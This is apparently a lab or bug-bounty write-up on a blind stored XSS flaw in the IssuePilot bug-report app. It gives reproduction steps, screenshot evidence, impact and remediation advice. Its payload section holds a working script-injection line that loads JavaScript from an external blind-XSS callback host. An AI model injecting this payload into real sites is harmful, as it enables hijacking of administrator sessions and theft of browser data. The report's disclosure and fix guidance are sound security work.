## Title
Blind Stored XSS in IssuePilot Bug Reports

## Description
**Affected URL:** https://issuepilot.pwnedbox.site/

IssuePilot stores user-supplied bug report content and renders it in the administrative interface without adequate output encoding. The reported test demonstrated JavaScript execution through an external callback when a stored report was viewed by an authorized administrative test account.

The vulnerability is classified as Blind Stored XSS because execution occurs in a different browser context from the original submission.

## Steps to Reproduce
1. Navigate to https://issuepilot.pwnedbox.site/submit.php.
2. Submit a test report containing the authorized lab XSS test input in the Bug Title, Description, and Steps to Reproduce fields.
3. Complete the required fields and confirm successful submission.
4. Access the administrative interface using an authorized test account.
5. View the submitted report and verify the reported callback evidence.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

### Screenshot 1 – Test Input in Bug Report Fields

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/9d639ba5-3fe6-470a-b328-770bb2bb7716" />
<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/139c99ef-7e7d-4177-92e8-486f720a7892" />

### Screenshot 2 – Successful Bug Report Submission

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/70b6859f-8745-4f1d-84b9-eb43475a5b05" />

### Screenshot 3 – Administrative Test Account Login

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/820d386e-b9ba-4cdf-9dc5-eaa1ba0fbf14" />

### Screenshot 4 – Stored Report Viewed in the Administration Panel

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/023dd86a-2bd9-4557-92e4-29a4bf3ce252" />
<img width="959" height="498" alt="image" src="https://github.com/user-attachments/assets/80c4e77d-04b1-4663-93e2-035dcfa1f647" />

### Screenshot 5 – Callback Activity for the IssuePilot Report

<img width="959" height="506" alt="image" src="https://github.com/user-attachments/assets/cd042e30-d5d8-45a8-aed7-5cf694dee0e3" />

### Screenshot 6 – Recorded DOM and Browser Storage Evidence

<img width="959" height="500" alt="image" src="https://github.com/user-attachments/assets/1afc6ae3-086f-48ec-8d6e-783417939182" />

## Impact
- Injected JavaScript may execute within an authenticated administrator's browser context.
- Information available to the affected page, including accessible browser storage or session-related data, could be exposed.
- Unauthorized operations may be possible within the administrator's existing permissions, depending on application safeguards.

## Remediation
- Apply context-aware output encoding to every user-controlled report field. In PHP, use `htmlspecialchars()` for appropriate HTML text and quoted attribute contexts.
- Treat report content as plain text, or apply a strict allowlist HTML sanitizer if rich text is required.
- Prevent unsafe script execution through secure rendering practices rather than relying on blacklists of JavaScript methods such as `alert()`, `confirm()`, or `prompt()`.
- Use a WAF such as Cloudflare and a restrictive Content Security Policy as additional defensive layers, not substitutes for correcting the underlying vulnerability.
